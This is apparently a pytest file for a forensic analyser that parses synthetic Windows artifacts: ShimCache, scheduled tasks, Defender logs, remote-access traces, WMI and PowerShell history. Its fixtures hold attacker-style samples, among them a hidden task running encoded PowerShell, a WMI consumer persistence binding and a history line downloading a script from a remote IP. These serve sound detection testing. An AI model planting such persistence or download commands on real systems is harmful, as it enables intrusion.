"""OS artifacts - Windows additions (analyser/extract/parsers/windows/{shimcache,tasks,activities,defender,
remote_access,wmi,usbextra,pshistory}.py, curated EVTX additions, artifact allow-list).

All inputs are SYNTHETIC and generated here from the documented layouts (no real logs, no personal data).
"""
from __future__ import annotations

import base64
import datetime as dt
import importlib.util
import io
import json
import pathlib
import sqlite3
import struct

from analyser.extract import analyse, sniff
from analyser.extract.model import AnalyseOptions

FIX = pathlib.Path(__file__).parent / "fixtures" / "windows"
_spec = importlib.util.spec_from_file_location("hivebuild", FIX / "hivebuild.py")
hb = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(hb)


def ts(s: str) -> float:
    return dt.datetime.strptime(s, "%Y-%m-%d %H:%M:%S").replace(tzinfo=dt.timezone.utc).timestamp()


def ftb(s: str) -> bytes:
    return struct.pack("<Q", hb.ft(ts(s)))


def run(name: str, b: bytes, path: str | None = None, **kw):
    ti = sniff(b[:65536], name, lambda: io.BytesIO(b))
    return analyse(lambda: io.BytesIO(b), name, len(b), ti, AnalyseOptions(logical_path=path, **kw))


def by_type(a, t):
    return [x for x in a.artifacts if x["type"] == t]


# ===================================================================== ShimCache
def _u16(s: str) -> bytes:
    return s.encode("utf-16-le")


def shim_win10(entries, header=0x34) -> bytes:
    out = bytearray(struct.pack("<I", header) + b"\0" * (header - 4))
    for path, mod, flag in entries:
        p = _u16(path)
        data = struct.pack("<I", flag)
        body = struct.pack("<H", len(p)) + p + ftb(mod) + struct.pack("<I", len(data)) + data
        out += b"10ts" + struct.pack("<II", 0x12345678, len(body)) + body
    return bytes(out)


def shim_win7_x64(entries) -> bytes:
    n = len(entries)
    hdr = bytearray(struct.pack("<II", 0xBADC0FEE, n) + b"\0" * (0x80 - 8))
    table = bytearray()
    strings = bytearray()
    str_base = 0x80 + 48 * n
    for path, mod, ins in entries:
        p = _u16(path)
        table += struct.pack("<HHIQQIIQQ", len(p), len(p) + 2, 0, str_base + len(strings), hb.ft(ts(mod)), ins, 0,
                             0, 0)
        strings += p + b"\0\0"
    return bytes(hdr + table + strings)


def shim_win81(entries) -> bytes:
    out = bytearray(struct.pack("<I", 0x80) + b"\0" * 0x7C)
    for path, mod, ins in entries:
        p = _u16(path)
        body = struct.pack("<H", len(p)) + p + struct.pack("<H", 0) + struct.pack("<II", ins, 0) + ftb(mod) + \
            struct.pack("<I", 0)
        out += b"10ts" + struct.pack("<II", 0, len(body)) + body
    return bytes(out)


def shim_vista_x86(entries) -> bytes:
    n = len(entries)
    table = bytearray()
    strings = bytearray()
    base = 8 + 24 * n
    for path, mod in entries:
        p = _u16(path)
        table += struct.pack("<HHIQQ", len(p), len(p) + 2, base + len(strings), hb.ft(ts(mod)), 0)
        strings += p + b"\0\0"
    return struct.pack("<II", 0xBADC0FFE, n) + bytes(table + strings)


def shim_xp(entries) -> bytes:
    out = bytearray(struct.pack("<II", 0xDEADBEEF, len(entries)) + b"\0" * (0x190 - 8))
    for path, mod, size in entries:
        p = _u16(path).ljust(528, b"\0")
        out += p + ftb(mod) + struct.pack("<Q", size) + ftb(mod)
    return bytes(out)


def test_shimcache_formats():
    from analyser.extract.parsers.windows import shimcache as sc
    fmt, e = sc.parse(shim_win10([("C:\\Tools\\nc64.exe", "2024-03-01 10:00:00", 1),
                                  ("\\??\\C:\\Windows\\System32\\cmd.exe", "2023-01-01 00:00:00", 0)]))
    assert fmt == "win10" and [x["path"] for x in e] == ["C:\\Tools\\nc64.exe", "C:\\Windows\\System32\\cmd.exe"]
    assert e[0]["_ts"] == ts("2024-03-01 10:00:00") and e[0]["data_flag"] == 1 and e[0]["position"] == 0
    fmt, e = sc.parse(shim_win10([("C:\\a.exe", "2024-01-01 00:00:00", 0)], header=0x30))
    assert fmt == "win10" and e[0]["path"] == "C:\\a.exe"
    fmt, e = sc.parse(shim_win7_x64([("C:\\x\\evil.exe", "2022-05-05 05:05:05", 2),
                                     ("C:\\y\\ok.exe", "2021-01-01 00:00:00", 0)]))
    assert fmt == "win7_x64" and e[0]["executed_flag"] is True and e[1]["executed_flag"] is False
    assert e[1]["path"] == "C:\\y\\ok.exe"
    fmt, e = sc.parse(shim_win81([("C:\\w81\\tool.exe", "2020-02-02 02:02:02", 2)]))
    assert fmt == "win8.1" and e[0]["path"] == "C:\\w81\\tool.exe" and e[0]["_ts"] == ts("2020-02-02 02:02:02")
    fmt, e = sc.parse(shim_vista_x86([("C:\\v\\a.exe", "2010-01-01 00:00:00")]))
    assert fmt == "vista_x86" and e[0]["path"] == "C:\\v\\a.exe"
    fmt, e = sc.parse(shim_xp([("C:\\xp\\b.exe", "2005-06-07 08:09:10", 1234)]))
    assert fmt == "xp" and e[0]["file_size"] == 1234
    assert sc.parse(b"garbage!" * 10) == (None, [])
    assert sc.parse(b"") == (None, [])


def system_hive_with_shim() -> bytes:
    K = hb.K
    shim = shim_win10([("C:\\Users\\Public\\upd.exe", "2024-03-04 12:00:00", 1),
                       ("C:\\Windows\\notepad.exe", "2023-01-01 00:00:00", 0)])
    cs = K("ControlSet001", subkeys=[
        K("Control", subkeys=[K("ComputerName", subkeys=[K("ComputerName", [hb.sz("ComputerName", "HOST1")])]),
                              K("Session Manager", subkeys=[K("AppCompatCache", [hb.binary("AppCompatCache", shim)])])])])
    cs2 = K("ControlSet002", subkeys=[K("Control", subkeys=[K("Session Manager", subkeys=[
        K("AppCompatCache", [hb.binary("AppCompatCache", shim)])])])])
    root = K("ROOT", subkeys=[K("Select", [hb.dword("Current", 1)]), cs, cs2])
    return hb.build(root, "emRoot\\System32\\Config\\SYSTEM")


def test_shimcache_from_system_hive():
    a = run("SYSTEM", system_hive_with_shim())
    sh = by_type(a, "win.shimcache")
    assert len(sh) == 2, "identical ControlSet002 copy must be skipped"
    assert sh[0]["data"]["path"] == "C:\\Users\\Public\\upd.exe" and sh[0]["ts"] == ts("2024-03-04 12:00:00")
    assert "NOT an execution time" in sh[0]["data"]["ts_basis"]
    assert sh[0]["locator"].startswith("win:reg:SYSTEM:ControlSet001\\Control\\Session Manager\\AppCompatCache")
    assert a.meta["shimcache_formats"] == ["win10"]


# ===================================================================== SOFTWARE: TaskCache + EMDMgmt
def _actions(cmd: str, args: str) -> bytes:
    def s(x):
        b = x.encode("utf-16-le")
        return struct.pack("<I", len(b)) + b
    return struct.pack("<H", 3) + s("LocalSystem") + struct.pack("<H", 0x6666) + s("") + s(cmd) + s(args) + s("") + \
        struct.pack("<H", 0)


def software_hive_tasks() -> bytes:
    K = hb.K
    gid = "{11111111-2222-3333-4444-555555555555}"
    gid2 = "{AAAAAAAA-2222-3333-4444-555555555555}"
    dyn = struct.pack("<I", 3) + ftb("2024-03-02 01:00:00") + ftb("2024-03-05 01:00:00") + struct.pack("<II", 0, 0)
    tc = K("TaskCache", subkeys=[
        K("Tree", subkeys=[K("Updater", [hb.sz("Id", gid), hb.dword("Index", 3)]),
                           K("Microsoft", subkeys=[K("Legit", [hb.sz("Id", gid2), hb.binary("SD", b"\1\0\4\x80")])])]),
        K("Tasks", subkeys=[K(gid, [hb.sz("Path", "\\Updater"), hb.sz("Author", "admin"),
                                    hb.binary("Actions", _actions("C:\\Users\\Public\\upd.exe", "/q")),
                                    hb.binary("DynamicInfo", dyn)]),
                            K(gid2, [hb.sz("Path", "\\Microsoft\\Legit")])])])
    emd = K("EMDMgmt", subkeys=[K("_??_USBSTOR#Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP#60A44C413A8CF03179A8023F"
                                  "&0#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}KINGSTON_1484377380",
                                  [hb.qword("LastTestedTime", 0)])])
    cv = K("CurrentVersion", [hb.sz("ProductName", "Windows 10 Pro")], [K("Schedule", subkeys=[tc]), emd])
    root = K("ROOT", subkeys=[K("Microsoft", subkeys=[K("Windows NT", subkeys=[cv])])])
    return hb.build(root, "emRoot\\System32\\Config\\SOFTWARE")


def test_taskcache_and_emdmgmt():
    a = run("SOFTWARE", software_hive_tasks())
    t = {x["data"].get("path"): x for x in by_type(a, "win.task")}
    up = t["\\Updater"]
    assert up["data"]["hidden_no_sd"] is True and "[no SD" in up["title"]
    assert up["data"]["actions"][0]["command"] == "C:\\Users\\Public\\upd.exe"
    assert up["data"]["actions"][0]["arguments"] == "/q"
    assert up["ts"] == ts("2024-03-02 01:00:00") and up["data"]["last_run"] == "2024-03-05T01:00:00Z"
    assert "hidden_no_sd" not in t["\\Microsoft\\Legit"]["data"]
    emd = [x for x in by_type(a, "win.mounted_device") if x["data"].get("kind") == "emdmgmt"]
    assert emd and emd[0]["data"]["volume_label"] == "KINGSTON"
    assert emd[0]["data"]["serial"] == "60A44C413A8CF03179A8023F"
    assert emd[0]["data"]["volume_serial"] == "%04X-%04X" % divmod(1484377380, 0x10000)


def test_ntuser_terminal_server_client():
    K = hb.K
    tsc = K("Terminal Server Client", subkeys=[
        K("Default", [hb.sz("MRU0", "10.20.30.40"), hb.sz("MRU1", "fileserver.corp.example")],
          lw=ts("2024-03-05 09:00:00")),
        K("Servers", subkeys=[K("10.20.30.40", [hb.sz("UsernameHint", "CORP\\operator")],
                                lw=ts("2024-03-05 09:00:05"))])])
    root = K("ROOT", subkeys=[K("Software", subkeys=[K("Microsoft", subkeys=[tsc])]),
                              K("Control Panel"), K("Environment")])
    a = run("NTUSER.DAT", hb.build(root, "\\??\\C:\\Users\\op\\ntuser.dat"))
    ra = by_type(a, "win.remote_access")
    mru = [x for x in ra if x["data"]["kind"] == "rdp_mru"]
    assert [x["data"]["host"] for x in mru] == ["10.20.30.40", "fileserver.corp.example"]
    assert mru[0]["ts"] == ts("2024-03-05 09:00:00") and mru[1]["ts"] is None
    srv = [x for x in ra if x["data"]["kind"] == "rdp_server"]
    assert srv[0]["data"]["username_hint"] == "CORP\\operator"


# ===================================================================== scheduled task files
TASK_XML = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Date>2024-03-02T10:15:00</Date><Author>HOST1\\admin</Author><URI>\\Updater</URI></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger>
    <TimeTrigger><StartBoundary>2024-03-02T10:20:00</StartBoundary><Repetition><Interval>PT5M</Interval></Repetition></TimeTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
  <Settings><Hidden>true</Hidden><Enabled>true</Enabled></Settings>
  <Actions Context="Author"><Exec><Command>powershell.exe</Command><Arguments>-w hidden -enc ZQBjAGgAbwA=</Arguments></Exec></Actions>
</Task>"""


def test_task_xml_utf16():
    b = b"\xff\xfe" + TASK_XML.encode("utf-16-le")
    a = run("Updater", b, "/Windows/System32/Tasks/Updater")
    t = by_type(a, "win.task")
    assert len(t) == 1
    d = t[0]["data"]
    assert d["uri"] == "\\Updater" and d["actions"][0]["command"] == "powershell.exe"
    assert d["registration_date_local"] == "2024-03-02 10:15:00" and t[0]["ts"] is None
    assert d["hidden"] == "true" and d["run_level"] == "HighestAvailable"
    assert {x["type"] for x in d["triggers"]} == {"LogonTrigger", "TimeTrigger"}
    assert "powershell.exe" in a.text


def test_task_xml_rejects_entities():
    from analyser.extract.parsers.windows import tasks
    evil = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "b">]><Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"/>'
    assert tasks.parse_xml(evil.encode(), "x") is None


def test_legacy_job():
    def s(x):
        return struct.pack("<H", len(x) + 1) + (x + "\0").encode("utf-16-le")
    fixed = struct.pack("<HH", 0x0601, 1) + b"\x11" * 16 + struct.pack("<HHHHHH", 0x44, 0, 0, 0, 0, 0) + \
        struct.pack("<III", 0, 0, 0) + struct.pack("<II", 0x41300, 0) + \
        struct.pack("<8H", 2024, 3, 2, 5, 11, 30, 0, 0)
    assert len(fixed) == 68
    b = fixed + struct.pack("<H", 0) + s("C:\\temp\\x.exe") + s("-silent") + s("C:\\temp") + s("admin") + s("")
    a = run("At1.job", b, "/Windows/Tasks/At1.job")
    t = by_type(a, "win.task")
    assert t and t[0]["data"]["application"] == "C:\\temp\\x.exe" and t[0]["data"]["last_run_local"] == \
        "2024-03-05 11:30:00"


# ===================================================================== Windows Timeline
def activities_db(path: pathlib.Path) -> bytes:
    con = sqlite3.connect(path)
    cols = ("Id BLOB, AppId TEXT, PackageIdHash TEXT, AppActivityId TEXT, ActivityType INT, ActivityStatus INT, "
            "LastModifiedTime INT, ExpirationTime INT, Payload BLOB, StartTime INT, EndTime INT, "
            "LastModifiedOnClient INT, ClipboardPayload TEXT, PlatformDeviceId TEXT")
    con.execute(f"CREATE TABLE Activity ({cols})")
    con.execute(f"CREATE TABLE ActivityOperation ({cols}, OperationType INT)")
    con.execute("CREATE TABLE Activity_PackageId (ActivityId BLOB, Platform TEXT, PackageName TEXT)")
    app = json.dumps([{"application": "Microsoft.Windows.Explorer", "platform": "windows_universal"},
                      {"application": "{6D809377-6AF0-444B-8957-A3773F02200E}\\Notepad++\\notepad++.exe",
                       "platform": "windows_win32"}])
    pl = json.dumps({"displayText": "plans.txt", "appDisplayName": "Notepad++", "activeDurationSeconds": 42,
                     "contentUri": "file:///C:/Users/op/plans.txt"})
    con.execute("INSERT INTO Activity VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (b"\x01" * 16, app, None, "x", 5, 1, int(ts("2024-03-05 10:01:00")), 0, pl.encode(),
                 int(ts("2024-03-05 10:00:00")), int(ts("2024-03-05 10:05:00")), 0, None, "dev1"))
    clip = json.dumps([{"content": base64.b64encode(b"secret account 12345").decode(), "formatName": "Text"}])
    con.execute("INSERT INTO ActivityOperation VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (b"\x02" * 16, app, None, "y", 10, 1, 0, 0, b"{}", int(ts("2024-03-05 10:02:00")), 0, 0, clip,
                 "dev1", 1))
    con.commit()
    con.close()
    return path.read_bytes()


def test_activities_cache(tmp_path):
    b = activities_db(tmp_path / "ActivitiesCache.db")
    a = run("ActivitiesCache.db", b, "/Users/op/AppData/Local/ConnectedDevicesPlatform/L.op/ActivitiesCache.db")
    acts = by_type(a, "win.activity")
    assert len(acts) == 2
    o = [x for x in acts if x["data"]["table"] == "Activity"][0]
    assert o["ts"] == ts("2024-03-05 10:00:00") and o["data"]["application"].endswith("notepad++.exe")
    assert o["data"]["display_text"] == "plans.txt" and o["data"]["active_duration_s"] == 42
    c = [x for x in acts if x["data"]["table"] == "ActivityOperation"][0]
    assert c["data"]["clipboard_text"] == "secret account 12345"
    assert any(x["type"] == "db.table" for x in a.artifacts), "generic SQLite extraction must still run"


# ===================================================================== Defender
MPLOG = """2024-03-05T10:00:01.123Z DETECTIONEVENT MPSOURCE_REALTIME HackTool:Win32/Mimikatz.D file:C:\\Users\\op\\Downloads\\mk.exe;
2024-03-05T10:00:02.000Z SDN:Issuing SDN query for \\Device\\HarddiskVolume3\\Users\\op\\Downloads\\mk.exe (\\Device\\HarddiskVolume3\\Users\\op\\Downloads\\mk.exe) (sha1=%s, sha2=%s)
2024-03-05T10:05:00.000Z ProcessImageName: nc64.exe, TotalTime: 31, Count: 2, MaxTime: 16, MaxTimeFile: x
2024-03-05T10:06:00.000Z ProcessImageName: nc64.exe, TotalTime: 10, Count: 1, MaxTime: 10, MaxTimeFile: y
2024-03-05T10:07:00.000Z Exclusion added: C:\\Users\\Public
""" % ("a" * 40, "b" * 64)


def test_mplog():
    b = b"\xff\xfe" + MPLOG.encode("utf-16-le")
    a = run("MPLog-20240301-101010.log", b, "/ProgramData/Microsoft/Windows Defender/Support/MPLog-20240301-101010.log")
    d = {x["data"]["kind"]: x for x in by_type(a, "win.defender")}
    assert d["detection"]["data"]["threat"] == "HackTool:Win32/Mimikatz.D"
    assert d["detection"]["ts"] == ts("2024-03-05 10:00:01")
    assert d["sdn_query"]["data"]["sha256"] == "b" * 64
    assert d["process_seen"]["data"]["image"] == "nc64.exe" and d["process_seen"]["data"]["records"] == 2
    assert d["config"]["data"]["message"].startswith("Exclusion added")
    assert "Mimikatz" in a.text


def test_defender_detection_history():
    strs = ["Magic.Version:1.2", "Trojan:Win32/Wacatac.B!ml", "file:_C:\\Users\\op\\Downloads\\inv.exe",
            "HOST1\\op", "explorer.exe"]
    b = b"\x08\x00\x00\x00" + b"\0" * 60 + b"".join(s.encode("utf-16-le") + b"\0\0\x01\x00" for s in strs)
    a = run("{ABCDEF01-0000-0000-0000-000000000000}", b,
            "/ProgramData/Microsoft/Windows Defender/Scans/History/Service/DetectionHistory/02/{ABCDEF01-0000}")
    d = by_type(a, "win.defender")[0]["data"]
    assert d["threat"] == "Trojan:Win32/Wacatac.B!ml" and d["resources"] == ["file:_C:\\Users\\op\\Downloads\\inv.exe"]
    assert d["users"] == ["HOST1\\op"] and by_type(a, "win.defender")[0]["ts"] is None


# ===================================================================== remote access
ADTRACE = """   info 2024-03-05 09:59:58.100       gsvc   4388   1848                    service - Started.
   info 2024-03-05 10:00:00.548       back   4388   1848  12  app.backend_session - Incoming session request: Remote Tech (987654321)
   info 2024-03-05 10:00:01.000       gsvc   4388   1848  12  anynet.any_socket - Logged in from 203.0.113.7:58541 on relay 4b6e8a2b.
   info 2024-03-05 10:00:02.000       back   4388   1848  12  app.session - Remote OS: Windows
"""


def test_anydesk_trace_and_connections():
    a = run("ad_svc.trace", ADTRACE.encode(), "/ProgramData/AnyDesk/ad_svc.trace")
    ra = by_type(a, "win.remote_access")
    kinds = [x["data"]["kind"] for x in ra]
    assert kinds == ["incoming_request", "logged_in_from", "remote_os"]
    assert ra[0]["data"]["remote_id"] == "987654321" and ra[1]["data"]["ip"] == "203.0.113.7"
    assert ra[1]["data"]["time_basis_assumed"] is True and ra[1]["ts"] == ts("2024-03-05 10:00:01")
    assert any(e.get("value") == "203.0.113.7" or "203.0.113.7" in str(e) for e in a.entities)
    b = b"Incoming    2024-03-05, 10:00    User    987654321    123456789\n"
    a = run("connection_trace.txt", b, "/ProgramData/AnyDesk/connection_trace.txt")
    c = by_type(a, "win.remote_access")[0]
    assert c["data"]["direction"] == "incoming" and c["data"]["remote_id"] == "987654321"
    assert c["ts"] == ts("2024-03-05 10:00:00")


def test_teamviewer():
    b = ("1234567890\tSUPPORT-PC\t05-03-2024 10:00:00\t05-03-2024 10:30:00\top\tRemoteControl\t"
         "{11111111-1111-1111-1111-111111111111}\n").encode()
    a = run("Connections_incoming.txt", b, "/Program Files (x86)/TeamViewer/Connections_incoming.txt")
    c = by_type(a, "win.remote_access")[0]
    assert c["data"]["remote_id"] == "1234567890" and c["ts"] == ts("2024-03-05 10:00:00")
    assert c["data"]["end"] == "2024-03-05T10:30:00Z" and c["data"]["connection_type"] == "RemoteControl"
    log = ("2024/03/05 10:00:01.123  1234  5678 S0   CPersistentParticipantManager::AddParticipant: [1234567890,-1], "
           "type=3, name=SUPPORT-PC\n2024/03/05 10:00:02.000  1234  5678 S0   nothing interesting\n").encode()
    a = run("TeamViewer15_Logfile.log", log, "/Program Files (x86)/TeamViewer/TeamViewer15_Logfile.log")
    r = by_type(a, "win.remote_access")
    assert len(r) == 1 and r[0]["ts"] is None and r[0]["data"]["time_local"] == "2024-03-05 10:00:01"


def test_rdp_file_and_bitmap_cache():
    rdp = "screen mode id:i:2\r\nfull address:s:10.20.30.40\r\nusername:s:CORP\\operator\r\n"
    a = run("Default.rdp", b"\xff\xfe" + rdp.encode("utf-16-le"), "/Users/op/Documents/Default.rdp")
    r = by_type(a, "win.remote_access")[0]
    assert r["data"]["host"] == "10.20.30.40" and r["data"]["username"] == "CORP\\operator"
    tile = b"\0" * 8 + struct.pack("<HH", 64, 64) + b"\x7f" * (64 * 64 * 4)
    b = b"RDP8bmp\x00" + struct.pack("<I", 6) + tile * 3
    a = run("Cache0000.bin", b, "/Users/op/AppData/Local/Microsoft/Terminal Server Client/Cache/Cache0000.bin")
    assert by_type(a, "win.remote_access")[0]["data"]["tiles"] == 3


# ===================================================================== WMI
def test_wmi_objects_data():
    blob = bytearray(b"\0" * 1000)
    blob += b"CommandLineEventConsumer\0\0EvilConsumer\0\0cmd.exe /c powershell -enc AAAA\0\0"
    blob += b"\0" * 300
    blob += b"__EventFilter\0EvilFilter\0SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE " \
            b"TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'\0"
    blob += b"\0" * 300
    blob += b"__FilterToConsumerBinding\0" + 'CommandLineEventConsumer.Name="EvilConsumer"'.encode("utf-16-le") + \
        b"\0\0" + '__EventFilter.Name="EvilFilter"'.encode("utf-16-le")
    blob += b"\0" * 300 + b"__FilterToConsumerBinding\0" + b'CommandLineEventConsumer.Name="BVTConsumer"\0' + \
        b'__EventFilter.Name="BVTFilter"\0'
    a = run("OBJECTS.DATA", bytes(blob), "/Windows/System32/wbem/Repository/OBJECTS.DATA")
    w = by_type(a, "win.wmi")
    bind = [x for x in w if x["data"]["kind"] == "binding"]
    assert {(x["data"]["consumer"], x["data"]["filter"]) for x in bind} == {("EvilConsumer", "EvilFilter"),
                                                                          ("BVTConsumer", "BVTFilter")}
    assert [x for x in bind if x["data"]["consumer"] == "BVTConsumer"][0]["data"]["known_default"] is True
    cons = [x for x in w if x["data"]["kind"] == "consumer"]
    assert cons[0]["data"]["consumer"] == "EvilConsumer" and "powershell" in cons[0]["data"]["command"]
    assert any(x["data"]["kind"] == "filter_query" and "__InstanceModificationEvent" in x["data"]["query"] for x in w)


# ===================================================================== USB extras, PowerShell, RecentFileCache
SETUPAPI = """[Device Install Log]
>>>  [Device Install (Hardware initiated) - USBSTOR\\Disk&Ven_SanDisk&Prod_Cruzer_Blade&Rev_1.00\\4C530001231109115142&0]
>>>  Section start 2024/03/01 09:15:00.123
     dvi: Searching for hardware ID(s):
<<<  Section end 2024/03/01 09:15:03.000
>>>  [Device Install (Hardware initiated) - USB\\VID_0781&PID_5567\\4C530001231109115142]
>>>  Section start 2024/03/01 09:14:59.000
"""


def test_setupapi():
    a = run("setupapi.dev.log", SETUPAPI.encode(), "/Windows/INF/setupapi.dev.log")
    s = by_type(a, "win.setupapi")
    assert len(s) == 2 and s[0]["data"]["serial"] == "4C530001231109115142"
    assert s[0]["data"]["first_install_local"] == "2024-03-01 09:15:00" and s[0]["ts"] is None
    assert s[1]["data"]["vid"] == "0781"


def test_powershell_history():
    txt = "Get-Process\nInvoke-WebRequest http://198.51.100.9/a.ps1 -OutFile a.ps1\nWrite-Host `\n  'two lines'\n"
    a = run("ConsoleHost_history.txt", txt.encode(),
            "/Users/op/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt")
    p = by_type(a, "win.powershell_history")
    assert [x["data"]["index"] for x in p] == [1, 2, 3] and p[1]["data"]["suspicious_pattern"] is True
    assert p[2]["data"]["command"].endswith("'two lines'") and p[0]["data"]["user"] == "op"


def test_recentfilecache():
    paths = ["c:\\windows\\system32\\a.exe", "c:\\users\\op\\downloads\\b.exe"]
    b = b"\xfe\xff\xee\xff\x11\x22\x00\x00\x03\x00\x00\x00\x01\x00\x00\x00" + b"\0" * 4
    for p in paths:
        b += struct.pack("<I", len(p)) + p.encode("utf-16-le") + b"\0\0"
    a = run("RecentFileCache.bcf", b, "/Windows/AppCompat/Programs/RecentFileCache.bcf")
    assert [x["data"]["path"] for x in by_type(a, "win.amcache")] == paths


# ===================================================================== curated EVTX additions (handlers)
def test_evtx_new_handlers():
    from analyser.extract.parsers.windows import evtx as ev
    t = ev.h_task(4698, {"TaskName": "\\Updater", "SubjectUserName": "op", "SubjectDomainName": "HOST1",
                         "TaskContent": "&lt;Exec&gt;&lt;Command&gt;C:\\x.exe&lt;/Command&gt;&lt;Arguments&gt;-q"
                                        "&lt;/Arguments&gt;&lt;/Exec&gt;"}, [])
    assert t[1] == "task" and t[2]["command"] == "C:\\x.exe -q" and "HOST1\\op" in t[0]
    w = ev.h_wmi(5861, {"Namespace": "//./root/subscription", "CONSUMER": 'CommandLineEventConsumer="Evil"'}, [])
    assert w[1] == "wmi" and "Evil" in w[0]
    d = ev.h_defender_state(5001, {}, [])
    assert "Real-time protection disabled" in d[0]
    r = ev.h_rdp_client(1024, {"Value": "10.0.0.5"}, [])
    assert r[1] == "rdp_outgoing" and r[2]["ip"] == "10.0.0.5"
    p = ev.h_process(4688, {"NewProcessName": "C:\\Windows\\System32\\whoami.exe", "CommandLine": "whoami /all",
                            "SubjectUserName": "op", "SubjectDomainName": "HOST1"}, [])
    assert p[0].startswith("Process created: whoami.exe") and p[2]["user"] == "HOST1\\op"
    assert ev._handler(1006, "Microsoft-Windows-Windows Defender") is ev.h_defender
    assert ev._handler(1006, "Microsoft-Windows-Partition") is ev.h_partition
    assert ev._handler(1102, "Microsoft-Windows-TerminalServices-ClientActiveXCore") is ev.h_rdp_client
    vbr = bytearray(512)
    vbr[3:11] = b"NTFS    "
    struct.pack_into("<Q", vbr, 0x48, 0x1122334455667788)
    assert ev.vbr_serial(vbr.hex()) == {"file_system": "NTFS", "volume_serial": "5566-7788"}
    fat = bytearray(512)
    fat[0x52:0x57] = b"FAT32"
    struct.pack_into("<I", fat, 0x43, 0xABCD1234)
    assert ev.vbr_serial(fat.hex())["volume_serial"] == "ABCD-1234"
    part = ev.h_partition(1006, {"Manufacturer": "SanDisk", "Model": "Cruzer", "SerialNumber": "4C53",
                                 "Capacity": "16000000000", "PartitionStyle": "0", "Vbr0": vbr.hex()}, [])
    assert part[2]["volume_serial"] == "5566-7788"


# ===================================================================== allow-list + non-artifacts
def test_allow_list_os_artifacts():
    from analyser.ingest.system_paths import classify
    for p in ("/ProgramData/Microsoft/Windows Defender/Scans/History/Service/DetectionHistory/02/X",
              "/Program Files (x86)/TeamViewer/Connections_incoming.txt", "/ProgramData/AnyDesk/ad_svc.trace",
              "/Windows/AppCompat/Programs/RecentFileCache.bcf", "/Windows/System32/Tasks/Updater",
              "/private/var/db/diagnostics/Persist/0000000000000001.tracev3", "/private/var/db/uuidtext/AB/CDEF",
              "/System/Volumes/Data/.fseventsd/00000000001a2b3c", "/etc/cron.d/backup", "/var/lib/dnf/history.sqlite",
              "/Library/LaunchDaemons/com.evil.plist", "/run/log/journal/abc/system.journal"):
        assert classify(p) == "artifact", p
    assert classify("/Windows/System32/notepad.exe") == "system"
    assert classify("/usr/bin/ls") == "system"


def test_ordinary_files_untouched():
    a = run("notes.txt", b"just some notes about a meeting\n", "/Users/op/Documents/notes.txt")
    assert not a.artifacts and "meeting" in a.text
    a = run("connections.txt", b"not a teamviewer file\n", "/Users/op/connections.txt")
    assert not a.artifacts and "teamviewer" in a.text


# ===================================================================== gap fillers: Bluetooth, Office MRU, notifications
def test_bluetooth_and_office_mru():
    K = hb.K
    bt = K("ControlSet001", subkeys=[K("Services", subkeys=[K("BTHPORT", subkeys=[K("Parameters", subkeys=[
        K("Devices", subkeys=[K("a0b1c2d3e4f5", [hb.binary("Name", b"Ravi's Earbuds\0"),
                                                 hb.qword("LastConnected", hb.ft(ts("2024-03-05 08:00:00")))])])])])])])
    a = run("SYSTEM", hb.build(K("ROOT", subkeys=[K("Select", [hb.dword("Current", 1)]), bt]), "SYSTEM"))
    b = by_type(a, "device.bluetooth")[0]
    assert b["data"]["name"] == "Ravi's Earbuds" and b["data"]["mac"] == "A0:B1:C2:D3:E4:F5"
    assert b["ts"] == ts("2024-03-05 08:00:00")
    ftx = "%016X" % hb.ft(ts("2024-03-04 16:00:00"))
    trust = ftb("2024-03-04 16:01:00") + b"\0" * 12 + struct.pack("<I", 0x7FFFFFFF)
    office = K("Office", subkeys=[K("16.0", subkeys=[K("Word", subkeys=[
        K("User MRU", subkeys=[K("LiveId_ABC", subkeys=[K("File MRU", [
            hb.sz("Item 1", f"[F00000000][T{ftx}][O00000000]*C:\\Users\\op\\Desktop\\invoice.docm")])])]),
        K("Security", subkeys=[K("Trusted Documents", subkeys=[K("TrustRecords", [
            hb.binary("%USERPROFILE%/Desktop/invoice.docm", trust)])])])])])])
    root = K("ROOT", subkeys=[K("Software", subkeys=[K("Microsoft", subkeys=[office])]), K("Control Panel"),
                              K("Environment")])
    a = run("NTUSER.DAT", hb.build(root, "\\??\\C:\\Users\\op\\ntuser.dat"))
    m = {x["data"]["kind"]: x for x in by_type(a, "win.mru") if x["data"].get("kind") in ("OfficeMRU", "TrustRecords")}
    assert m["OfficeMRU"]["data"]["path"].endswith("invoice.docm") and m["OfficeMRU"]["ts"] == ts("2024-03-04 16:00:00")
    assert m["TrustRecords"]["data"]["macros_enabled"] is True and m["TrustRecords"]["ts"] == ts("2024-03-04 16:01:00")


def test_windows_notifications(tmp_path):
    p = tmp_path / "wpndatabase.db"
    con = sqlite3.connect(p)
    con.execute("CREATE TABLE NotificationHandler (RecordId INTEGER PRIMARY KEY, PrimaryId TEXT, HandlerType TEXT)")
    con.execute("CREATE TABLE Notification (Id INTEGER PRIMARY KEY, HandlerId INT, Type TEXT, Payload BLOB, Tag TEXT, "
                "\"Group\" TEXT, ExpiryTime INT, ArrivalTime INT)")
    con.execute("INSERT INTO NotificationHandler VALUES (1, 'Microsoft.SkypeApp_kzf8qxf38zg5c!App', 'app:toast')")
    xml = b'<toast><visual><binding template="ToastGeneric"><text>Unknown</text><text>Transfer done &amp; deleted</text>' \
          b'</binding></visual></toast>'
    con.execute("INSERT INTO Notification VALUES (1, 1, 'toast', ?, 't', 'g', 0, ?)", (xml, hb.ft(ts("2024-03-05 10:00:00"))))
    con.commit()
    con.close()
    a = run("wpndatabase.db", p.read_bytes(), "/Users/op/AppData/Local/Microsoft/Windows/Notifications/wpndatabase.db")
    n = by_type(a, "app.notification")[0]
